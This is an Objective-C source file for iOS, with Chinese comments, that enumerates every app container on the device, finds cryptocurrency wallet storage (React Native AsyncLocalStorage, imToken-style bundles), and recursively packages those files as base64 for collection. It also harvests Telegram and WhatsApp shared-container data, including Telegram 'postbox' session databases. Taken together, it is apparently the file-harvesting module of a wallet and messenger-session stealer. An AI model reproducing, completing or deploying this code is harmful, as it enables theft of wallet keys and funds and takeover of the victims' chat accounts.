#import "WalletFS.h"
#include <fnmatch.h>   // expandOne 逐段通配用 fnmatch（和源码 Utils.expandOne 一致）

@implementation WalletFS

+ (NSString *)containersRoot {
    return @"/var/mobile/Containers/Data/Application";
}

/// 读容器元数据拿 bundleId
+ (NSString *)bundleIdOfContainer:(NSString *)dir {
    NSString *meta = [dir stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"];
    NSData *d = [NSData dataWithContentsOfFile:meta];
    if (!d.length) return nil;
    id o = [NSPropertyListSerialization propertyListWithData:d
                                                     options:NSPropertyListImmutable
                                                      format:NULL
                                                       error:NULL];
    if (![o isKindOfClass:[NSDictionary class]]) return nil;
    NSString *bid = ((NSDictionary *)o)[@"MCMMetadataIdentifier"];
    return [bid isKindOfClass:[NSString class]] ? bid : nil;
}

+ (NSString *)containerPathFor:(NSString *)bundleId {
    static NSMutableDictionary *cache = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ cache = [NSMutableDictionary dictionary]; });
    @synchronized (cache) {
        NSString *c = cache[bundleId];
        if (c) return c;
    }

    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray *dirs = [fm contentsOfDirectoryAtPath:[self containersRoot] error:NULL];
    for (NSString *d in dirs) {
        NSString *full = [[self containersRoot] stringByAppendingPathComponent:d];
        NSString *bid = [self bundleIdOfContainer:full];
        if (!bid) continue;
        @synchronized (cache) { cache[bid] = full; }
        if ([bid isEqualToString:bundleId]) return full;
    }
    return nil;
}

+ (NSArray<NSDictionary *> *)probeAllContainers {
    NSMutableArray *out = [NSMutableArray array];
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *root = [self containersRoot];

    NSArray *dirs = [fm contentsOfDirectoryAtPath:root error:NULL];
    if (!dirs) {
        // 连目录都列不出来 —— 沙箱没放开，这条要报上去
        return @[ @{ @"root": root, @"error": @"cannot list containers root" } ];
    }

    for (NSString *d in dirs) {
        NSString *full = [root stringByAppendingPathComponent:d];
        NSString *bid = [self bundleIdOfContainer:full];

        NSMutableDictionary *row = [NSMutableDictionary dictionary];
        row[@"dir"] = d;
        row[@"bundleId"] = bid ?: @"(no-metadata)";

        // 试读：容器根目录能否列出
        NSError *err = nil;
        NSArray *top = [fm contentsOfDirectoryAtPath:full error:&err];
        row[@"readable"] = @(top != nil);
        if (err) row[@"error"] = err.localizedDescription ?: @"";
        if (top) row[@"top"] = [top componentsJoinedByString:@","];

        [out addObject:row];
    }
    return out;
}

/// 在容器里递归找 RCTAsyncLocalStorage_V1（不同 App 层级不一样）
+ (NSString *)asyncStorageDirIn:(NSString *)container {
    NSFileManager *fm = [NSFileManager defaultManager];
    // 常见位置先直接试
    NSArray *cands = @[
        @"Library/Application Support/RCTAsyncLocalStorage_V1",
        @"Documents/RCTAsyncLocalStorage_V1",
    ];
    for (NSString *c in cands) {
        NSString *p = [container stringByAppendingPathComponent:c];
        BOOL isDir = NO;
        if ([fm fileExistsAtPath:p isDirectory:&isDir] && isDir) return p;
    }
    // 兜底：扫两层
    NSArray *l1 = @[@"Library/Application Support", @"Library", @"Documents", @"tmp"];
    for (NSString *a in l1) {
        NSString *base = [container stringByAppendingPathComponent:a];
        NSArray *sub = [fm contentsOfDirectoryAtPath:base error:NULL];
        for (NSString *s in sub) {
            if ([s isEqualToString:@"RCTAsyncLocalStorage_V1"]) {
                return [base stringByAppendingPathComponent:s];
            }
            NSString *deeper = [[base stringByAppendingPathComponent:s]
                                stringByAppendingPathComponent:@"RCTAsyncLocalStorage_V1"];
            BOOL isDir = NO;
            if ([fm fileExistsAtPath:deeper isDirectory:&isDir] && isDir) return deeper;
        }
    }
    return nil;
}

+ (NSDictionary *)asyncStorageOf:(NSString *)bundleId {
    NSString *container = [self containerPathFor:bundleId];
    if (!container) return @{ @"error": @"container not found", @"bundleId": bundleId };

    NSString *dir = [self asyncStorageDirIn:container];
    if (!dir) return @{ @"error": @"RCTAsyncLocalStorage_V1 not found",
                        @"container": container, @"bundleId": bundleId };

    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *manPath = [dir stringByAppendingPathComponent:@"manifest.json"];
    NSData *manData = [NSData dataWithContentsOfFile:manPath];
    if (!manData.length) {
        return @{ @"error": @"manifest.json unreadable",
                  @"dir": dir, @"bundleId": bundleId };
    }
    id man = [NSJSONSerialization JSONObjectWithData:manData options:0 error:NULL];
    if (![man isKindOfClass:[NSDictionary class]]) {
        return @{ @"error": @"manifest.json not json", @"dir": dir };
    }

    NSMutableDictionary *keys = [NSMutableDictionary dictionary];
    NSMutableArray *keyNames = [NSMutableArray array];

    for (NSString *k in (NSDictionary *)man) {
        [keyNames addObject:k];
        id v = ((NSDictionary *)man)[k];
        if ([v isKindOfClass:[NSString class]]) {
            keys[k] = v;
            continue;
        }
        // null = 值在 <md5(key)> 文件里，这里不重算 md5，直接把目录里所有文件都收进来
    }

    // 大值文件：目录下除 manifest.json 以外的都读一遍
    NSMutableDictionary *files = [NSMutableDictionary dictionary];
    for (NSString *fn in [fm contentsOfDirectoryAtPath:dir error:NULL]) {
        if ([fn isEqualToString:@"manifest.json"]) continue;
        NSString *p = [dir stringByAppendingPathComponent:fn];
        NSData *d = [NSData dataWithContentsOfFile:p];
        if (!d.length || d.length > 8 * 1024 * 1024) continue;
        NSString *s = [[NSString alloc] initWithData:d encoding:NSUTF8StringEncoding];
        if (s.length) files[fn] = s;
    }

    return @{ @"dir": dir,
              @"container": container,
              @"bundleId": bundleId,
              @"keyNames": keyNames,
              @"keys": keys,
              @"files": files };
}

+ (NSData *)readFile:(NSString *)relPath inContainer:(NSString *)bundleId {
    NSString *container = [self containerPathFor:bundleId];
    if (!container) return nil;
    return [NSData dataWithContentsOfFile:[container stringByAppendingPathComponent:relPath]];
}

#pragma mark - 采集打包

/// 递归把一个目录下的文件加进 out（跳过符号链接/超大文件）
+ (void)addPath:(NSString *)abs
            rel:(NSString *)rel
         bundle:(NSString *)bundleId
            out:(NSMutableArray *)out
          bytes:(NSUInteger *)bytes
          limit:(NSUInteger)limit
          depth:(NSInteger)depth {
    if (depth > 6 || *bytes >= limit) return;
    NSFileManager *fm = [NSFileManager defaultManager];

    BOOL isDir = NO;
    if (![fm fileExistsAtPath:abs isDirectory:&isDir]) return;

    if (isDir) {
        NSArray *sub = [fm contentsOfDirectoryAtPath:abs error:NULL];
        for (NSString *s in sub) {
            if (*bytes >= limit) return;
            [self addPath:[abs stringByAppendingPathComponent:s]
                      rel:[rel stringByAppendingPathComponent:s]
                   bundle:bundleId
                      out:out
                    bytes:bytes
                    limit:limit
                    depth:depth + 1];
        }
        return;
    }

    // 只收 Regular 文件，别把符号链接/设备文件带进来
    NSDictionary *attr = [fm attributesOfItemAtPath:abs error:NULL];
    if (!attr || ![attr[NSFileType] isEqualToString:NSFileTypeRegular]) return;
    unsigned long long size = [attr[NSFileSize] unsignedLongLongValue];
    if (size == 0 || size > 16 * 1024 * 1024) return;
    if (*bytes + size > limit) return;

    NSData *d = [NSData dataWithContentsOfFile:abs];
    if (!d.length) return;

    *bytes += d.length;
    [out addObject:@{
        @"p": [bundleId stringByAppendingPathComponent:rel],
        @"d": [d base64EncodedStringWithOptions:0],
    }];
}

+ (NSDictionary *)collectPackage:(NSString *)bundleId
                           paths:(NSArray<NSString *> *)relPaths
                           limit:(NSUInteger)maxBytes {
    NSString *container = [self containerPathFor:bundleId];
    if (!container) {
        return @{ @"error": @"container not found", @"bundleId": bundleId, @"files": @[] };
    }

    NSMutableArray *out = [NSMutableArray array];
    NSUInteger bytes = 0;
    for (NSString *rel in relPaths) {
        NSString *clean = [rel stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
        while ([clean hasSuffix:@"/"]) clean = [clean substringToIndex:clean.length - 1];
        if (!clean.length) continue;
        NSString *abs = [container stringByAppendingPathComponent:clean];
        [self addPath:abs rel:clean bundle:bundleId out:out bytes:&bytes
                limit:maxBytes depth:0];
        if (bytes >= maxBytes) break;
    }

    return @{ @"files": out, @"bytes": @(bytes), @"bundleId": bundleId, @"container": container };
}


+ (NSArray<NSString *> *)listFilesIn:(NSString *)relDir container:(NSString *)bundleId {
    NSString *container = [self containerPathFor:bundleId];
    if (!container) return @[];
    NSString *dir = [container stringByAppendingPathComponent:relDir];
    NSArray *all = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dir error:NULL];
    return all ?: @[];
}

/// 递归列文件树：@"相对路径|大小"，用来确定钱包把数据放在哪
+ (NSArray<NSString *> *)treeOfContainer:(NSString *)bundleId
                                maxDepth:(NSInteger)maxDepth
                              maxEntries:(NSInteger)maxEntries {
    NSMutableArray *out = [NSMutableArray array];
    NSString *container = [self containerPathFor:bundleId];
    if (!container) return out;

    NSFileManager *fm = [NSFileManager defaultManager];
    NSMutableArray *stack = [NSMutableArray arrayWithObject:@[@"", @(0)]];
    while (stack.count && (NSInteger)out.count < maxEntries) {
        NSArray *cur = stack.lastObject;
        [stack removeLastObject];
        NSString *rel = cur[0];
        NSInteger depth = [cur[1] integerValue];
        if (depth > maxDepth) continue;

        NSString *dir = rel.length ? [container stringByAppendingPathComponent:rel] : container;
        NSArray *names = [fm contentsOfDirectoryAtPath:dir error:NULL];
        for (NSString *n in names) {
            if ((NSInteger)out.count >= maxEntries) break;
            NSString *childRel = rel.length ? [rel stringByAppendingPathComponent:n] : n;
            NSString *full = [container stringByAppendingPathComponent:childRel];
            BOOL isDir = NO;
            [fm fileExistsAtPath:full isDirectory:&isDir];
            if (isDir) {
                [out addObject:[NSString stringWithFormat:@"%@/|dir", childRel]];
                [stack addObject:@[childRel, @(depth + 1)]];
            } else {
                NSDictionary *attr = [fm attributesOfItemAtPath:full error:NULL];
                unsigned long long sz = [attr fileSize];
                [out addObject:[NSString stringWithFormat:@"%@|%llu", childRel, sz]];
            }
        }
    }
    return out;
}

#pragma mark - AppGroup（Telegram / WhatsApp）

/// AppGroup 容器根
+ (NSString *)appGroupRoot {
    return @"/var/mobile/Containers/Shared/AppGroup";
}

+ (NSString *)appGroupPathFor:(NSString *)groupId {
    static NSMutableDictionary *cache = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ cache = [NSMutableDictionary dictionary]; });
    @synchronized (cache) {
        NSString *c = cache[groupId];
        if (c) return c;
    }
    NSFileManager *fm = [NSFileManager defaultManager];
    for (NSString *d in [fm contentsOfDirectoryAtPath:[self appGroupRoot] error:NULL] ?: @[]) {
        NSString *full = [[self appGroupRoot] stringByAppendingPathComponent:d];
        NSString *gid = [self bundleIdOfContainer:full];      // 元数据里同一个键名
        if (!gid) continue;
        @synchronized (cache) { cache[gid] = full; }
        if ([gid isEqualToString:groupId]) return full;
    }
    return nil;
}

/// 把 `account-*/postbox/` 这类路径按实际目录展开（逐段处理 * 通配）
/// 是否含通配符（和源码 Utils.hasWildcard 一致）
+ (BOOL)hasWildcard:(NSString *)rel {
    return [rel rangeOfString:@"*"].location != NSNotFound ||
           [rel rangeOfString:@"?"].location != NSNotFound;
}

/**
 * 把一条可能带通配的相对路径展开成容器内真实存在的相对路径。
 * 对应源码 Utils.expandOne：逐段展开，段内用 fnmatch（支持 * 和 ?），
 * 跳过点开头文件，每段最多 256 个结果（异常目录不拖垮采集）。
 */
+ (NSArray<NSString *> *)expandOne:(NSString *)pattern root:(NSString *)root {
    NSMutableArray *cur = [NSMutableArray arrayWithObject:@""];
    NSFileManager *fm = [NSFileManager defaultManager];

    for (NSString *seg in [pattern componentsSeparatedByString:@"/"]) {
        if (seg.length == 0) continue;
        BOOL wild = [self hasWildcard:seg];
        NSMutableArray *next = [NSMutableArray array];

        for (NSString *prefix in cur) {
            if (!wild) {
                NSString *cand = prefix.length ? [prefix stringByAppendingPathComponent:seg] : seg;
                NSString *abs = [root stringByAppendingPathComponent:cand];
                if ([fm fileExistsAtPath:abs]) [next addObject:cand];
                continue;
            }
            NSString *absDir = prefix.length ? [root stringByAppendingPathComponent:prefix] : root;
            for (NSString *name in [fm contentsOfDirectoryAtPath:absDir error:NULL] ?: @[]) {
                if ([name hasPrefix:@"."]) continue;
                if (fnmatch([seg UTF8String], [name UTF8String], 0) != 0) continue;
                [next addObject:prefix.length ? [prefix stringByAppendingPathComponent:name] : name];
            }
        }

        if (next.count > 256) next = [[next subarrayWithRange:NSMakeRange(0, 256)] mutableCopy];
        cur = next;
        if (!cur.count) break;
    }
    NSMutableArray *out = [NSMutableArray array];
    for (NSString *p in cur) if (p.length) [out addObject:p];
    return out;
}

/**
 * 容器内限深度找同名目录（广度优先）。
 * 对应源码 Utils.findDirNamed：TG 各版本把 accounts-metadata / postbox 放在不同层级
 * （例如 telegram-data/ 下），跳过 media / cache 这类几十 GB 的目录。
 */
+ (NSString *)findDirNamed:(NSString *)want root:(NSString *)root maxDepth:(NSInteger)maxDepth {
    if (!want.length) return nil;
    NSSet *skip = [NSSet setWithArray:@[ @"media", @"cache", @"cache-storage", @"storage", @"logs" ]];
    NSFileManager *fm = [NSFileManager defaultManager];
    NSMutableArray *queue = [NSMutableArray arrayWithObject:@""];

    for (NSInteger depth = 0; depth <= maxDepth; depth++) {
        if (!queue.count) break;
        NSMutableArray *nextQueue = [NSMutableArray array];
        for (NSString *rel in queue) {
            NSString *abs = rel.length ? [root stringByAppendingPathComponent:rel] : root;
            for (NSString *name in [fm contentsOfDirectoryAtPath:abs error:NULL] ?: @[]) {
                if ([name hasPrefix:@"."] || [skip containsObject:name]) continue;
                BOOL isDir = NO;
                NSString *child = [abs stringByAppendingPathComponent:name];
                if (![fm fileExistsAtPath:child isDirectory:&isDir] || !isDir) continue;
                NSString *relChild = rel.length ? [rel stringByAppendingPathComponent:name] : name;
                if ([name isEqualToString:want]) return relChild;
                if (depth + 1 <= maxDepth) [nextQueue addObject:relChild];
            }
        }
        queue = nextQueue;
    }
    return nil;
}

/// 递归收一个目录下的所有文件
+ (void)collectDir:(NSString *)rel root:(NSString *)root archiveBase:(NSString *)archiveBase
           initial:(NSString *)initial
             into:(NSMutableArray *)files bytes:(NSUInteger *)bytes limit:(NSUInteger)limit {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *dir = rel.length ? [root stringByAppendingPathComponent:rel] : root;
    for (NSString *n in [fm contentsOfDirectoryAtPath:dir error:NULL] ?: @[]) {
        if (*bytes >= limit) return;
        NSString *childRel = rel.length ? [rel stringByAppendingPathComponent:n] : n;
        NSString *full = [root stringByAppendingPathComponent:childRel];
        BOOL isDir = NO;
        [fm fileExistsAtPath:full isDirectory:&isDir];
        if (isDir) {
            [self collectDir:childRel root:root archiveBase:archiveBase initial:initial into:files bytes:bytes limit:limit];
            continue;
        }
        unsigned long long size = [[fm attributesOfItemAtPath:full error:NULL] fileSize];
        if (size > 64 * 1024 * 1024) continue;
        if (*bytes + size > limit) continue;

        // 0 字节文件也要收：原版包里有（lock / placeholder 之类），
        // 之前这里 if (!data.length) continue 把它们全丢了，
        // 这就是 1284 个文件 vs 895 个的差距。
        NSData *data = [NSData dataWithContentsOfFile:full];
        if (!data) continue;                       // 读不出来才跳过（权限问题）
        NSString *b64 = data.length ? [data base64EncodedStringWithOptions:0] : @"";
        *bytes += data.length;
        // 归档路径 = archiveBase + (相对被采目录的尾段)
        NSString *tail = childRel;
        if (initial.length && [childRel hasPrefix:initial]) {
            tail = [childRel substringFromIndex:initial.length];
            while ([tail hasPrefix:@"/"]) tail = [tail substringFromIndex:1];
        }
        if (!tail.length) continue;
        [files addObject:@{ @"p": [archiveBase stringByAppendingPathComponent:tail],
                            @"d": b64 }];
    }
}


/**
 * 严格按采集配置的 items 采 AppGroup 容器。
 * 完全对齐源码 ThreeOneOSFive/helpers/Utils.swift 的 expandedItems：
 *   ① "/" 或 "." → 整个容器根
 *   ② 带通配 → expandOne 逐段 fnmatch 展开
 *   ③ 展开为空 / 目录不存在 → findDirNamed 找同名目录（深度≤3，跳过 media/cache/…）
 *   ④ 命中的目录整目录递归收文件（单文件 ≤32MB，总量 limit）
 * TG 的 account-<n>/postbox 每台设备账号 ID 不同，必须在这里展开。
 */
/**
 * 按采集配置采 AppGroup 容器，落盘结构与源码 Utils.collectOne 完全一致：
 *
 *   源码行为（ThreeOneOSFive/helpers/Utils.swift）：
 *     L1449  sources = (itemURL, itemURL.lastPathComponent)   // 只保留最后一段
 *     L1476  transferItem(at: source.url, into: stagingURL)   // 拷进 <appName>/ 下
 *     L1536  createZIPArchive(containing: [stagingURL])       // 归档根 = <appName>/
 *
 *   所以中间层（容器 UUID / telegram-data / account-<id>）不保留，只留配置项的尾段。
 *   TG 的实际路径 telegram-data/account-130136.../postbox → 归档里是 <appName>/postbox
 *
 * @param appName 归档根目录名（对应源码 appFolderName；空则用 bundleId 推导）
 */
+ (NSDictionary *)collectAppGroup:(NSString *)groupId
                            items:(NSArray<NSDictionary *> *)items
                          appName:(NSString *)appName
                            limit:(NSUInteger)maxBytes {
    NSMutableArray *files = [NSMutableArray array];
    NSUInteger bytes = 0;

    NSString *root = [self appGroupPathFor:groupId];
    if (!root) return @{ @"files": files, @"bytes": @0, @"error": @"appgroup not found" };

    NSString *archiveRoot = appName.length ? appName : [self folderNameForBundle:groupId];
    NSFileManager *fm = [NSFileManager defaultManager];
    NSMutableSet *seen = [NSMutableSet set];
    NSMutableArray *debug = [NSMutableArray array];

    // 把一个真实目录按「归档路径 = archiveRoot[/<尾段>]/<目录内相对路径>」收进来
    void (^takeDir)(NSString *, NSString *) = ^(NSString *rel, NSString *leaf) {
        NSString *key = [NSString stringWithFormat:@"%@|%@", rel ?: @"", leaf ?: @""];
        if ([seen containsObject:key]) return;
        [seen addObject:key];
        NSString *base = leaf.length ? [archiveRoot stringByAppendingPathComponent:leaf] : archiveRoot;
        [debug addObject:[NSString stringWithFormat:@"dir:%@ -> %@", rel.length ? rel : @".", base]];
        [self collectDir:rel root:root archiveBase:base initial:rel into:files bytes:&bytes limit:maxBytes];
    };

    for (NSDictionary *item in items) {
        if (bytes >= maxBytes) break;
        NSString *type = [item[@"type"] isKindOfClass:[NSString class]] ? item[@"type"] : @"dir";
        NSString *raw = [item[@"path"] isKindOfClass:[NSString class]] ? item[@"path"] : @"";

        NSString *path = [raw stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
        BOOL wholeContainer = ([path isEqualToString:@"/"] || [path isEqualToString:@"."] || [path isEqualToString:@"./"]);
        path = [path stringByTrimmingCharactersInSet:[NSCharacterSet characterSetWithCharactersInString:@"/"]];

        // ① 整容器：直接把容器根内容放进 <archiveRoot>/
        if (wholeContainer || path.length == 0) {
            takeDir(@"", @"");
            continue;
        }

        NSString *leaf = [path lastPathComponent];   // 对应源码 itemURL.lastPathComponent

        // 单文件项
        if ([type isEqualToString:@"file"] || [type isEqualToString:@"single"]) {
            NSString *full = [root stringByAppendingPathComponent:path];
            NSData *data = [NSData dataWithContentsOfFile:full];
            if (data.length && data.length <= 32 * 1024 * 1024 && bytes + data.length <= maxBytes) {
                bytes += data.length;
                NSString *arc = [archiveRoot stringByAppendingPathComponent:leaf];
                [files addObject:@{ @"p": arc, @"d": [data base64EncodedStringWithOptions:0] }];
                [debug addObject:[NSString stringWithFormat:@"file:%@ -> %@", path, arc]];
            }
            continue;
        }

        // ② 带通配：展开命中
        if ([self hasWildcard:path]) {
            NSArray *expanded = [self expandOne:path root:root];
            if (expanded.count) {
                for (NSString *rel in expanded) {
                    BOOL isDir = NO;
                    [fm fileExistsAtPath:[root stringByAppendingPathComponent:rel] isDirectory:&isDir];
                    // 每条命中保留自己的尾段（account-1/postbox 与 account-2/postbox 不互相覆盖）
                    NSString *hitLeaf = expanded.count > 1 ? [rel lastPathComponent] : leaf;
                    if (isDir) {
                        takeDir(rel, hitLeaf);
                    } else {
                        NSData *data = [NSData dataWithContentsOfFile:[root stringByAppendingPathComponent:rel]];
                        if (data.length && data.length <= 32 * 1024 * 1024 && bytes + data.length <= maxBytes) {
                            bytes += data.length;
                            NSString *arc = [archiveRoot stringByAppendingPathComponent:hitLeaf];
                            [files addObject:@{ @"p": arc, @"d": [data base64EncodedStringWithOptions:0] }];
                        }
                    }
                }
                continue;
            }
            // ③ 展不出来 → 找同名目录（源码 findDirNamed），尾段仍用配置项的尾段
            NSString *found = [self findDirNamed:leaf root:root maxDepth:3];
            if (found) {
                [debug addObject:[NSString stringWithFormat:@"wildcard %@ → same-name dir %@", path, found]];
                takeDir(found, leaf);
            } else {
                [debug addObject:[NSString stringWithFormat:@"wildcard %@ → no match", path]];
            }
            continue;
        }

        // 无通配目录
        BOOL isDir = NO;
        [fm fileExistsAtPath:[root stringByAppendingPathComponent:path] isDirectory:&isDir];
        if (isDir) {
            takeDir(path, leaf);
            continue;
        }
        NSString *found = [self findDirNamed:leaf root:root maxDepth:3];
        if (found) {
            [debug addObject:[NSString stringWithFormat:@"missing %@ → same-name dir %@", path, found]];
            takeDir(found, leaf);
        } else {
            [debug addObject:[NSString stringWithFormat:@"missing %@ → not found", path]];
        }
    }

    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    out[@"files"] = files;
    out[@"bytes"] = @(bytes);
    out[@"archiveRoot"] = archiveRoot ?: @"";
    if (!files.count) out[@"error"] = [debug componentsJoinedByString:@" | "] ?: @"no files matched";
    else out[@"debug"] = [debug componentsJoinedByString:@" | "];
    return out;
}

/// 归档根目录名，对应源码 appFolderName：group.ph.telegra.Telegraph -> telegraph
+ (NSString *)folderNameForBundle:(NSString *)bundleId {
    NSString *bid = bundleId ?: @"";
    if ([bid hasPrefix:@"group."]) {
        NSString *trimmed = [bid substringFromIndex:6];
        NSString *last = [trimmed lastPathComponent];      // 已无斜杠，等同最后一段
        NSArray *parts = [trimmed componentsSeparatedByString:@"."];
        if (parts.count) last = parts.lastObject;
        return [last lowercaseString] ?: @"group";
    }
    NSArray *parts = [bundleId componentsSeparatedByString:@"."];
    NSString *last = parts.count ? parts.lastObject : bid;
    if ([last.lowercaseString isEqualToString:@"app"] && parts.count > 1) {
        // im.token.app -> imtoken
        NSMutableArray *p = [parts mutableCopy];
        [p removeLastObject];
        return [[p componentsJoinedByString:@""] lowercaseString];
    }
    return [last lowercaseString] ?: @"app";
}

@end
